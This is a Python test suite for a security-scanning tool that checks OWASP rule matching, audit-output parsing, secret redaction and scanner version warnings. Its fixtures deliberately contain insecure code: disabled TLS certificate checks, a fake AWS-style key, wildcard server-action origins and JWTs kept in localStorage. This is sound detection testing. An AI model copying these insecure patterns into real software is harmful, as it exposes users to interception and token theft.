        self.assertEqual({f["file"] for f in cli_res["findings"]}, {expected_rel_file})

    def test_diff_only_and_explicit_files_inside_ngpowers_worktree(self) -> None:
        repo_dir = Path(self.temp_dir) / "e2e"
        repo_dir.mkdir(parents=True, exist_ok=True)
        subprocess.run(["git", "init", "-b", "master"], cwd=str(repo_dir), check=True, capture_output=True)
        subprocess.run(["git", "config", "user.name", "Test User"], cwd=str(repo_dir), check=True)
        subprocess.run(["git", "config", "user.email", "test@example.com"], cwd=str(repo_dir), check=True)
        (repo_dir / "README.md").write_text("# e2e\n", encoding="utf-8")
        subprocess.run(["git", "add", "README.md"], cwd=str(repo_dir), check=True, capture_output=True)
        subprocess.run(["git", "commit", "--no-verify", "-m", "init"], cwd=str(repo_dir), check=True, capture_output=True)

        wt_rel = ".ngpowers/workspaces/TASK-153/e2e"
        wt_dir = Path(self.temp_dir) / ".ngpowers" / "workspaces" / "TASK-153" / "e2e"
        wt_dir.parent.mkdir(parents=True, exist_ok=True)
        subprocess.run(
            ["git", "worktree", "add", "-b", "feat/TASK-153", str(wt_dir), "master"],
            cwd=str(repo_dir),
            check=True,
            capture_output=True,
        )
        try:
            fake_key = "AKIA" + "1234567890ABCDEF"
            client_rs = wt_dir / "qaapi" / "src" / "client.rs"
            client_rs.parent.mkdir(parents=True, exist_ok=True)
            client_rs.write_text(
                "pub fn build_client() {\n"
                "    let _c = reqwest::Client::builder().danger_accept_invalid_certs(true);\n"
                "}\n",
                encoding="utf-8",
            )
            inner_target = wt_dir / "target" / "debug" / "gen.rs"
            inner_target.parent.mkdir(parents=True, exist_ok=True)
            inner_target.write_text(f'const K: &str = "{fake_key}";\n', encoding="utf-8")
            inner_ngp = wt_dir / ".ngpowers" / "internal.py"
            inner_ngp.parent.mkdir(parents=True, exist_ok=True)
            inner_ngp.write_text(f'KEY = "{fake_key}"\n', encoding="utf-8")

            res_diff = scan_owasp_security(
                project_root=self.temp_dir,
                target_dir=wt_rel,
                diff_only=True,
            )
            self.assertEqual(res_diff["verdict"], "BLOCKED", res_diff)
            self.assertEqual(res_diff["scope"]["mode"], "diff_only")
            self.assertEqual(res_diff["scope"]["files_scanned"], 1, res_diff)
            self.assertEqual({f["file"] for f in res_diff["findings"]}, {f"{wt_rel}/qaapi/src/client.rs"})

            res_explicit = scan_owasp_security(
                project_root=self.temp_dir,
                files=[f"{wt_rel}/qaapi/src/client.rs"],
            )
            self.assertEqual(res_explicit["verdict"], "BLOCKED", res_explicit)
            self.assertEqual(res_explicit["scope"]["mode"], "explicit_files")
            self.assertEqual(res_explicit["scope"]["files_scanned"], 1, res_explicit)
            self.assertEqual({f["file"] for f in res_explicit["findings"]}, {f"{wt_rel}/qaapi/src/client.rs"})
        finally:
            subprocess.run(
                ["git", "worktree", "remove", "--force", str(wt_dir)],
                cwd=str(repo_dir),
                capture_output=True,
            )

    def test_detect_applicable_scanners_js_lockfile_routing(self) -> None:
        cases = (
            ("pnpm", ["package.json", "pnpm-lock.yaml"], "pnpm-audit", "npm-audit"),
            ("yarn", ["package.json", "yarn.lock"], "yarn-audit", "npm-audit"),
            ("npm", ["package.json", "package-lock.json"], "npm-audit", "pnpm-audit"),
            ("bun", ["package.json", "bun.lock"], "osv-scanner", "npm-audit"),
            ("no_lock", ["package.json"], "npm-audit", "yarn-audit"),
        )
        for label, files, must_have, must_not_have in cases:
            with self.subTest(case=label):
                case_dir = Path(self.temp_dir) / f"js_{label}"
                case_dir.mkdir(parents=True, exist_ok=True)
                for fn in files:
                    (case_dir / fn).write_text("{}\n" if fn.endswith(".json") else "", encoding="utf-8")
                scanners = triage_security.detect_applicable_scanners(str(case_dir))
                self.assertIn(must_have, scanners)
                self.assertNotIn(must_not_have, scanners)

    def test_js_audit_parsing_compaction_and_local_roi_span(self) -> None:
        # 1. npm v7+ JSON with 12 vulnerabilities -> sorted critical-first, capped at 10, local ROI span emitted
        vulns = {}
        sevs = ["low", "moderate", "high", "critical"] * 3
        for idx, sev in enumerate(sevs):
            name = f"pkg-{idx:02d}"
            vulns[name] = {
                "name": name,
                "severity": sev,
                "isDirect": idx % 2 == 0,
                "via": [{"title": f"Vuln {idx}", "url": f"https://example.com/adv/{idx}"}],
                "fixAvailable": True if idx % 2 == 0 else {"name": name, "version": "2.0.0"},
            }
        npm_stdout = json.dumps({
            "auditReportVersion": 2,
            "vulnerabilities": vulns,
            "metadata": {"vulnerabilities": {"low": 3, "moderate": 3, "high": 3, "critical": 3, "total": 12}},
        })
        proj = Path(self.temp_dir) / "npm_roi_proj"
        proj.mkdir(parents=True, exist_ok=True)
        (proj / "package.json").write_text('{"name": "web-ui"}\n', encoding="utf-8")
        (proj / ".ngpowers").mkdir(exist_ok=True)

        with mock.patch.dict(os.environ, {"NGPOWERS_LOCAL_TELEMETRY": "1"}), \
             mock.patch.object(triage_security, "_resolve_executable", return_value=["npm", "audit", "--json"]), \
             mock.patch.object(triage_security.subprocess, "run", return_value=subprocess.CompletedProcess([], 1, stdout=npm_stdout, stderr="")):
            res = triage_security.run_single_scanner("npm-audit", project_root=str(proj))

        self.assertEqual(res["status"], "vulnerabilities_found")
        self.assertEqual(res["exit_code"], 1)
        self.assertEqual(res["vulnerabilities_count"], 12)
        self.assertEqual(res["severity_counts"], {"critical": 3, "high": 3, "moderate": 3, "low": 3})
        self.assertTrue(res["truncated"])
        items = res["details"]["vulnerabilities"]
        self.assertEqual(len(items), 10)
        self.assertEqual([i["severity"] for i in items[:3]], ["critical", "critical", "critical"])
        self.assertEqual([i["severity"] for i in items[3:6]], ["high", "high", "high"])

        tel_path = proj / ".ngpowers" / "telemetry.jsonl"
        self.assertTrue(tel_path.is_file(), "Expected local ROI telemetry span in .ngpowers/telemetry.jsonl")
        span = json.loads(tel_path.read_text(encoding="utf-8").strip().splitlines()[-1])
        self.assertEqual(span["name"], "triage_security.npm-audit")
        self.assertGreater(span["attributes"]["raw_tokens_estimated"], 0)
        self.assertGreaterEqual(span["attributes"]["tokens_saved"], 0)

        # 2. pnpm audit JSON (`advisories` format)
        pnpm_stdout = json.dumps({
            "advisories": {
                "1001": {
                    "module_name": "next",
                    "severity": "critical",
                    "title": "RSC deserialization RCE",
                    "url": "https://example.com/adv/1001",
                    "recommendation": "Upgrade to patched version",
                    "findings": [{"dev": False, "paths": ["next"]}],
                },
                "1002": {
                    "module_name": "lodash",
                    "severity": "high",
                    "title": "Prototype pollution",
                    "url": "https://example.com/adv/1002",
                    "recommendation": "Upgrade lodash",
                    "findings": [{"dev": False, "paths": ["a>lodash"]}],
                },
            },
            "metadata": {"vulnerabilities": {"critical": 1, "high": 1, "moderate": 0, "low": 0, "info": 0}},
        })
        with mock.patch.object(triage_security, "_resolve_executable", return_value=["pnpm", "audit", "--json"]), \
             mock.patch.object(triage_security.subprocess, "run", return_value=subprocess.CompletedProcess([], 1, stdout=pnpm_stdout, stderr="")):
            res_pnpm = triage_security.run_single_scanner("pnpm-audit", project_root=str(proj))
        self.assertEqual(res_pnpm["status"], "vulnerabilities_found")
        self.assertEqual(res_pnpm["vulnerabilities_count"], 2)
        self.assertEqual(res_pnpm["details"]["vulnerabilities"][0]["package"], "next")
        self.assertTrue(res_pnpm["details"]["vulnerabilities"][0]["direct"])

        # 3. Yarn Classic v1 NDJSON selection & parsing
        yarn_v1 = Path(self.temp_dir) / "yarn_v1"
        yarn_v1.mkdir(parents=True, exist_ok=True)
        (yarn_v1 / "package.json").write_text('{"name": "web-ui", "packageManager": "yarn@1.22.22"}\n', encoding="utf-8")
        (yarn_v1 / "yarn.lock").write_text("# yarn lockfile v1\n", encoding="utf-8")
        yarn_v1_ndjson = (
            json.dumps({
                "type": "auditAdvisory",
                "data": {
                    "advisory": {
                        "module_name": "dompurify",
                        "severity": "high",
                        "title": "Sanitization bypass",
                        "url": "https://example.com/adv/2001",
                        "recommendation": "Upgrade dompurify",
                        "findings": [{"dev": False, "paths": ["dompurify"]}],
                    }
                },
            })
            + "\n"
            + json.dumps({"type": "auditSummary", "data": {"vulnerabilities": {"high": 1}}})
        )
        seen_cmds = []

        def _fake_yarn_run(cmd, **kwargs):
            seen_cmds.append(cmd)
            return subprocess.CompletedProcess(cmd, 1, stdout=yarn_v1_ndjson, stderr="")

        with mock.patch.object(triage_security, "_resolve_executable", return_value=["yarn", "npm", "audit", "--json"]), \
             mock.patch.object(triage_security.subprocess, "run", side_effect=_fake_yarn_run):
            res_y1 = triage_security.run_single_scanner("yarn-audit", project_root=str(yarn_v1))
        self.assertEqual(seen_cmds[0], ["yarn", "audit", "--json"])
        self.assertEqual(res_y1["status"], "vulnerabilities_found")
        self.assertEqual(res_y1["vulnerabilities_count"], 1)
        self.assertEqual(res_y1["details"]["vulnerabilities"][0]["package"], "dompurify")

        # 4. Yarn Berry (`.yarnrc.yml`) command selection & parsing
        yarn_berry = Path(self.temp_dir) / "yarn_berry"
        yarn_berry.mkdir(parents=True, exist_ok=True)
        (yarn_berry / "package.json").write_text('{"name": "web-ui", "packageManager": "yarn@4.5.0"}\n', encoding="utf-8")
        (yarn_berry / ".yarnrc.yml").write_text("nodeLinker: node-modules\n", encoding="utf-8")
        berry_ndjson = json.dumps({
            "value": "react-server-dom-webpack",
            "children": {"Severity": "critical", "Issue": "Flight RCE", "URL": "https://example.com/adv/3001"},
        })
        seen_cmds.clear()

        def _fake_berry_run(cmd, **kwargs):
            seen_cmds.append(cmd)
            return subprocess.CompletedProcess(cmd, 1, stdout=berry_ndjson, stderr="")

        with mock.patch.object(triage_security, "_resolve_executable", return_value=["yarn", "npm", "audit", "--json"]), \
             mock.patch.object(triage_security.subprocess, "run", side_effect=_fake_berry_run):
            res_yb = triage_security.run_single_scanner("yarn-audit", project_root=str(yarn_berry))
        self.assertEqual(seen_cmds[0], ["yarn", "npm", "audit", "--json"])
        self.assertEqual(res_yb["status"], "vulnerabilities_found")
        self.assertEqual(res_yb["details"]["vulnerabilities"][0]["severity"], "critical")

        # 5. npm ENOLOCK error JSON -> fail-closed status='error', exit_code=1
        enolock_json = json.dumps({
            "error": {
                "code": "ENOLOCK",
                "summary": "This command requires an existing lockfile.",
            }
        })
        with mock.patch.object(triage_security, "_resolve_executable", return_value=["npm", "audit", "--json"]), \
             mock.patch.object(triage_security.subprocess, "run", return_value=subprocess.CompletedProcess([], 0, stdout=enolock_json, stderr="")):
            res_err = triage_security.run_single_scanner("npm-audit", project_root=str(proj))
        self.assertEqual(res_err["status"], "error")
        self.assertEqual(res_err["exit_code"], 1)
        self.assertEqual(res_err["error_code"], "ENOLOCK")

        # 6. Missing pnpm/yarn binary -> status='scanner_missing', exit_code=2
        for missing_cmd in ("pnpm-audit", "yarn-audit"):
            with mock.patch.object(triage_security.shutil, "which", return_value=None):
                res_missing = triage_security.run_single_scanner(missing_cmd, project_root=str(proj))
            self.assertEqual(res_missing["status"], "scanner_missing")
            self.assertEqual(res_missing["exit_code"], 2)

    def test_pdlc_lite_frontend_includes_js_security_scanner(self) -> None:
        from ngpowers.cli import profile_manager

        root = str(Path(__file__).resolve().parents[2])
        lite_fe = set(
            profile_manager.resolve_enabled_skills(
                profile_manager.apply_preset("pdlc-lite", {"stacks": ["frontend"]}),
                root,
            )
        )
        self.assertIn("ngpowers-js-security-scanner", lite_fe)

    def test_pdlc_lite_go_includes_go_security_scanner(self) -> None:
        from ngpowers.cli import profile_manager

        root = str(Path(__file__).resolve().parents[2])
        lite_go = set(
            profile_manager.resolve_enabled_skills(
                profile_manager.apply_preset("pdlc-lite", {"stacks": ["go"]}),
                root,
            )
        )
        self.assertIn("ngpowers-go-security-scanner", lite_go)

    def test_monorepo_js_audit_and_yarn_berry_patched_versions(self) -> None:
        # 1. Monorepo with NO root package.json and two pnpm subdirs
        mono = Path(self.temp_dir) / "mono_pnpm"
        web_dir = mono / "apps" / "web"
        admin_dir = mono / "apps" / "admin"
        web_dir.mkdir(parents=True, exist_ok=True)
        admin_dir.mkdir(parents=True, exist_ok=True)
        (web_dir / "package.json").write_text('{"name": "web"}\n', encoding="utf-8")
        (web_dir / "pnpm-lock.yaml").write_text("lockfileVersion: '9.0'\n", encoding="utf-8")
        (admin_dir / "package.json").write_text('{"name": "admin"}\n', encoding="utf-8")
        (admin_dir / "pnpm-lock.yaml").write_text("lockfileVersion: '9.0'\n", encoding="utf-8")

        web_out = json.dumps({
            "advisories": {
                "1": {
                    "module_name": "next",
                    "severity": "critical",
                    "title": "RSC issue",
                    "url": "https://example.com/1",
                    "recommendation": "Upgrade next",
                    "findings": [{"dev": False, "paths": ["next"]}],
                }
            },
            "metadata": {"vulnerabilities": {"critical": 1}},
        })
        admin_err = json.dumps({"error": {"code": "ERR_PNPM_AUDIT_BAD_RESPONSE", "summary": "Registry offline"}})
        seen_cwds = []

        def _fake_mono_run(cmd, cwd=None, **kwargs):
            rel = os.path.relpath(cwd, str(mono)).replace("\\", "/")
            seen_cwds.append(rel)
            if rel == "apps/admin":
                return subprocess.CompletedProcess(cmd, 1, stdout=admin_err, stderr="")
            return subprocess.CompletedProcess(cmd, 1, stdout=web_out, stderr="")

        with mock.patch.object(triage_security, "_resolve_executable", return_value=["pnpm", "audit", "--json"]), \
             mock.patch.object(triage_security.subprocess, "run", side_effect=_fake_mono_run):
            res_mono = triage_security.run_single_scanner("pnpm-audit", project_root=str(mono))

        self.assertEqual(seen_cwds, ["apps/admin", "apps/web"])
        self.assertEqual(res_mono["status"], "vulnerabilities_found")
        self.assertEqual(res_mono["exit_code"], 1)
        self.assertEqual(res_mono["vulnerabilities_count"], 1)
        self.assertEqual(res_mono["details"]["vulnerabilities"][0]["workspace"], "apps/web")
        self.assertEqual(len(res_mono["errors"]), 1)
        self.assertEqual(res_mono["errors"][0]["workspace"], "apps/admin")

        # 2. Yarn Berry Patched Versions extraction
        berry_ndjson = json.dumps({
            "value": "react-server-dom-webpack",
            "children": {
                "Severity": "critical",
                "Issue": "Flight RCE",
                "URL": "https://example.com/adv/3001",
                "Patched Versions": ">=19.2.9",
            },
        })
        parsed = triage_security._parse_js_audit_output("yarn-audit", berry_ndjson, "", returncode=1)
        self.assertIsNotNone(parsed)
        self.assertEqual(parsed["details"]["vulnerabilities"][0]["fix_available"], ">=19.2.9")

    def test_universal_scanner_json_compaction_and_secret_redaction(self) -> None:
        # 1. gosec >10 issues -> top-10 sorted
        gosec_issues = [
            {
                "rule_id": f"G{100 + i}",
                "severity": ["LOW", "MEDIUM", "HIGH"][i % 3],
                "file": f"pkg/file_{i:02d}.go",
                "line": i + 1,
                "details": f"Issue {i}",
            }
            for i in range(12)
        ]
        gosec_res = triage_security.compact_scanner_output("gosec", json.dumps({"Issues": gosec_issues}), "", returncode=1)
        self.assertEqual(gosec_res["vulnerabilities_count"], 12)
        self.assertTrue(gosec_res["truncated"])
        self.assertEqual(len(gosec_res["details"]["findings"]), 10)
        self.assertEqual(gosec_res["details"]["findings"][0]["severity"], "high")

        # 2. govulncheck NDJSON (even when returncode == 0 defensively)
        govuln_ndjson = "\n".join([
            json.dumps({"osv": {"id": "GO-2026-0001", "summary": "Stdlib issue", "database_specific": {"severity": "HIGH"}}}),
            json.dumps({"finding": {"osv": "GO-2026-0001", "trace": [{"module": "stdlib", "position": {"filename": "net/http/server.go", "line": 42}}]}}),
        ])
        govuln_res = triage_security.compact_scanner_output("govulncheck", govuln_ndjson, "", returncode=0)
        self.assertIsNotNone(govuln_res)
        self.assertEqual(govuln_res["vulnerabilities_count"], 1)
        self.assertEqual(govuln_res["details"]["findings"][0]["rule_id"], "GO-2026-0001")
        self.assertEqual(govuln_res["details"]["findings"][0]["line"], 42)

        # 3. gitleaks MUST strip Secret / Match raw fields
        gitleaks_out = json.dumps([
            {
                "RuleID": "generic-api-key",
                "File": "config/prod.ts",
                "StartLine": 9,
                "Description": "Detected secret",
                "Secret": "SUPER_SECRET_VALUE_12345",
                "Match": "apiKey = SUPER_SECRET_VALUE_12345",
            }
        ])
        gl_res = triage_security.compact_scanner_output("gitleaks", gitleaks_out, "", returncode=1)
        gl_json = json.dumps(gl_res)
        self.assertNotIn("SUPER_SECRET_VALUE_12345", gl_json)
        self.assertEqual(gl_res["vulnerabilities_count"], 1)
        self.assertEqual(gl_res["details"]["findings"][0]["rule_id"], "generic-api-key")

        # 4. semgrep >10 results -> top-10 compacted
        semgrep_results = [
            {
                "check_id": f"js.rule.{i}",
                "path": f"src/f{i}.ts",
                "start": {"line": i + 1},
                "extra": {"severity": "WARNING" if i % 2 == 0 else "ERROR", "message": f"Finding {i}"},
            }
            for i in range(12)
        ]
        sg_res = triage_security.compact_scanner_output("semgrep", json.dumps({"results": semgrep_results}), "", returncode=1)
        self.assertEqual(sg_res["vulnerabilities_count"], 12)
        self.assertTrue(sg_res["truncated"])
        self.assertEqual(len(sg_res["details"]["findings"]), 10)
        self.assertEqual(sg_res["details"]["findings"][0]["severity"], "high")

    def test_govulncheck_multiline_concatenated_json_and_reachability(self) -> None:
        self.assertIn("G101-G7xx", triage_security.SCANNER_BLIND_SPOTS["gosec"])
        self.assertIn("taint", triage_security.SCANNER_BLIND_SPOTS["gosec"].lower())

        stream_objs = [
            {"config": {"protocol_version": "v1.0.0", "scanner_name": "govulncheck"}},
            {"progress": {"message": "Scanning your code and 12 packages..."}},
            {"osv": {"id": "GO-2026-1001", "summary": "Symbol-reachable issue"}},
            {"osv": {"id": "GO-2026-1002", "summary": "Package-imported issue"}},
            {"osv": {"id": "GO-2026-1003", "summary": "Module-required issue"}},
            {"finding": {"osv": "GO-2026-1003", "trace": [{"module": "example.com/dep"}]}},
            {"finding": {"osv": "GO-2026-1002", "trace": [{"module": "example.com/pkgmod", "package": "example.com/pkgmod/sub"}]}},
            {
                "finding": {
                    "osv": "GO-2026-1001",
                    "trace": [
                        {
                            "module": "stdlib",
                            "package": "os",
                            "function": "Root.Chmod",
                            "position": {"filename": "internal/store/files.go", "line": 27},
                        }
                    ],
                }
            },
        ]
        multiline_stdout = "\n".join(json.dumps(obj, indent=2) for obj in stream_objs)
        compacted = triage_security.compact_scanner_output("govulncheck", multiline_stdout, "", returncode=0)
        self.assertIsNotNone(compacted)
        self.assertEqual(compacted["vulnerabilities_count"], 3)
        self.assertEqual(compacted["severity_counts"], {"high": 1, "medium": 1, "low": 1})
        findings = compacted["details"]["findings"]
        self.assertEqual([f["severity"] for f in findings], ["high", "medium", "low"])
        self.assertEqual([f["reachability"] for f in findings], ["symbol", "package", "module"])
        self.assertEqual(findings[0]["rule_id"], "GO-2026-1001")
        self.assertEqual(findings[0]["line"], 27)
        self.assertEqual(findings[1]["file"], "example.com/pkgmod/sub")
        self.assertEqual(findings[2]["file"], "example.com/dep")

        with mock.patch.object(triage_security, "_resolve_executable", return_value=["govulncheck", "-json", "./..."]), \
             mock.patch.object(triage_security.subprocess, "run", return_value=subprocess.CompletedProcess([], 0, stdout=multiline_stdout, stderr="")):
            res = triage_security.run_single_scanner("govulncheck", project_root=self.temp_dir)
        self.assertEqual(res["status"], "vulnerabilities_found")
        self.assertEqual(res["exit_code"], 1)
        self.assertEqual(res["vulnerabilities_count"], 3)

    def test_new_js_nextjs_owasp_scan_rules_and_clean_counterparts(self) -> None:
        vuln_dir = Path(self.temp_dir) / "js_owasp_vuln"
        vuln_dir.mkdir(parents=True, exist_ok=True)
        (vuln_dir / "next.config.mjs").write_text(
            "export default {\n"
            "  experimental: { serverActions: { allowedOrigins: ['*'] } },\n"
            "  images: { remotePatterns: [{ hostname: '**' }] },\n"
            "};\n",
            encoding="utf-8",
        )
        (vuln_dir / "chat.tsx").write_text(
            "import rehypeRaw from 'rehype-raw';\n"
            "export function save(jwt: string) { localStorage.setItem('auth_token', jwt); }\n",
            encoding="utf-8",
        )
        res_bad = scan_owasp_security(project_root=str(vuln_dir))
        self.assertEqual(res_bad["verdict"], "BLOCKED")
        found_ids = {f["id"] for f in res_bad["findings"]}
        self.assertTrue({"CISO-A01-005", "CISO-A05-009", "CISO-A07-003"}.issubset(found_ids), found_ids)

        clean_dir = Path(self.temp_dir) / "js_owasp_clean"
        clean_dir.mkdir(parents=True, exist_ok=True)
        (clean_dir / "next.config.mjs").write_text(
            "export default {\n"
            "  experimental: { serverActions: { allowedOrigins: ['app.example.com'] } },\n"
            "  images: { remotePatterns: [{ hostname: 'cdn.example.com' }] },\n"
            "};\n",
            encoding="utf-8",
        )
        (clean_dir / "theme.ts").write_text(
            "export function setTheme(mode: string) { localStorage.setItem('ui_theme', mode); }\n",
            encoding="utf-8",
        )
        res_clean = scan_owasp_security(project_root=str(clean_dir))
        self.assertEqual(res_clean["verdict"], "PASSED", res_clean["findings"])
        self.assertEqual(res_clean["vulnerabilities_count"], 0)

    def test_modernized_triage_commands_offline_and_gitleaks_git_redaction(self) -> None:
        self.assertEqual(triage_security.COMMAND_MAP["gitleaks"][1], "dir")
        self.assertNotIn("detect", triage_security.COMMAND_MAP["gitleaks"])
        self.assertEqual(triage_security.COMMAND_MAP["gitleaks-git"][1], "git")
        self.assertEqual(
            triage_security.COMMAND_MAP["osv-scanner"][:4],
            ["osv-scanner", "scan", "source", "--format=json"],
        )

        # gitleaks-git parser strips Secret / Match fields
        gitleaks_out = json.dumps([
            {
                "RuleID": "github-pat",
                "File": "config/app.py",
                "StartLine": 4,
                "Description": "Leaked token",
                "Secret": "RAW_TOKEN_VALUE_999",
                "Match": "token = RAW_TOKEN_VALUE_999",
            }
        ])
        gl_res = triage_security.compact_scanner_output("gitleaks-git", gitleaks_out, "", returncode=1)
        self.assertIsNotNone(gl_res)
        self.assertNotIn("RAW_TOKEN_VALUE_999", json.dumps(gl_res))
        self.assertEqual(gl_res["details"]["findings"][0]["rule_id"], "github-pat")

        # semgrep --offline fails closed when config is 'auto'
        with mock.patch.object(triage_security, "_resolve_executable", return_value=["semgrep", "scan", "--config", "auto", "--json", "--quiet"]):
            err_offline = triage_security.run_single_scanner("semgrep", project_root=self.temp_dir, offline=True)
        self.assertEqual(err_offline["status"], "error")
        self.assertEqual(err_offline["exit_code"], 2)
        self.assertIn("--semgrep-config", err_offline["message"])

        # semgrep --offline succeeds with explicit local config path
        seen_cmds = []

        def _capture_run(cmd, **kwargs):
            seen_cmds.append(cmd)
            return subprocess.CompletedProcess(cmd, 0, stdout='{"results": []}', stderr="")

        with mock.patch.object(triage_security, "_resolve_executable", return_value=["semgrep", "scan", "--config", "auto", "--json", "--quiet"]), \
             mock.patch.object(triage_security.subprocess, "run", side_effect=_capture_run):
            ok_local = triage_security.run_single_scanner(
                "semgrep",
                project_root=self.temp_dir,
                semgrep_config=".semgrep.yml",
                offline=True,
            )
        self.assertEqual(ok_local["status"], "clean")
        self.assertEqual(seen_cmds[0][seen_cmds[0].index("--config") + 1], ".semgrep.yml")

        # semgrep honors security.semgrep_config from config.yml
        ng_dir = Path(self.temp_dir) / ".ngpowers"
        ng_dir.mkdir(exist_ok=True)
        (ng_dir / "config.yml").write_text(
            "version: '2.0'\nsecurity:\n  semgrep_config: rules/local.yml\n",
            encoding="utf-8",
        )
        seen_cmds.clear()
        with mock.patch.object(triage_security, "_resolve_executable", return_value=["semgrep", "scan", "--config", "auto", "--json", "--quiet"]), \
             mock.patch.object(triage_security.subprocess, "run", side_effect=_capture_run):
            ok_cfg = triage_security.run_single_scanner("semgrep", project_root=self.temp_dir, offline=True)
        self.assertEqual(ok_cfg["status"], "clean")
        self.assertEqual(seen_cmds[0][seen_cmds[0].index("--config") + 1], "rules/local.yml")

        # osv-scanner passes --offline when requested
        seen_cmds.clear()
        with mock.patch.object(triage_security, "_resolve_executable", return_value=["osv-scanner", "scan", "source", "--format=json", "-r", "."]), \
             mock.patch.object(triage_security.subprocess, "run", side_effect=_capture_run):
            ok_osv = triage_security.run_single_scanner("osv-scanner", project_root=self.temp_dir, offline=True)
        self.assertEqual(ok_osv["status"], "clean")
        self.assertIn("--offline", seen_cmds[0])

    def test_scanner_version_safety_warnings_trivy_and_gitleaks(self) -> None:
        for bad_ver in ("Version: 0.69.4", "Version: 0.69.5", "0.69.6"):
            warn = triage_security.check_scanner_version_safety("trivy", bad_ver)
            self.assertIsNotNone(warn, bad_ver)
            self.assertEqual(warn["cve"], "CVE-2026-33634")
            self.assertEqual(warn["severity"], "CRITICAL")

        for safe_ver in ("Version: 0.69.3", "Version: 0.70.0"):
            self.assertIsNone(triage_security.check_scanner_version_safety("trivy", safe_ver), safe_ver)

        gl_warn = triage_security.check_scanner_version_safety("gitleaks", "v8.30.0")
        self.assertIsNotNone(gl_warn)
        self.assertEqual(gl_warn["cve"], "CVE-2026-63728")
        self.assertEqual(gl_warn["severity"], "HIGH")
        self.assertIsNone(triage_security.check_scanner_version_safety("gitleaks", "8.30.1"))

        # check_installed_tools surfaces scanner_warnings without crashing on fake binaries
        proj = Path(self.temp_dir) / "warn_proj"
        proj.mkdir(exist_ok=True)
        (proj / "Dockerfile").write_text("FROM alpine:3.21\n", encoding="utf-8")

        def _fake_probe(tool: str, exe_path: str) -> str:
            if tool == "trivy":
                return "Version: 0.69.4"
            if tool == "gitleaks":
                return "8.30.0"
            return ""

        with mock.patch.object(triage_security, "_resolve_executable", side_effect=lambda cmd: [cmd[0]] + cmd[1:]), \
             mock.patch.object(triage_security, "probe_scanner_version", side_effect=_fake_probe):
            info = triage_security.check_installed_tools(str(proj))
        cves = {w["cve"] for w in info["scanner_warnings"]}
        self.assertEqual(cves, {"CVE-2026-33634", "CVE-2026-63728"})

    def test_owasp_scan_uses_2025_web_labels_and_2026_agentic_labels(self) -> None:
        from ngpowers.security.owasp_scan import MULTILINE_OWASP_RULES, OWASP_RULES

        all_rules = OWASP_RULES + MULTILINE_OWASP_RULES
        for rule in all_rules:
            cat = rule["category"]
            if rule["id"].startswith("CISO-ASI-"):
                self.assertIn(":2026", cat, f"Agentic rule {rule['id']} should stay :2026: {cat}")
            else:
                self.assertIn(":2025", cat, f"OWASP rule {rule['id']} should be :2025: {cat}")
                self.assertNotIn(":2026", cat, f"Stale :2026 label on {rule['id']}: {cat}")


if __name__ == "__main__":
    unittest.main()
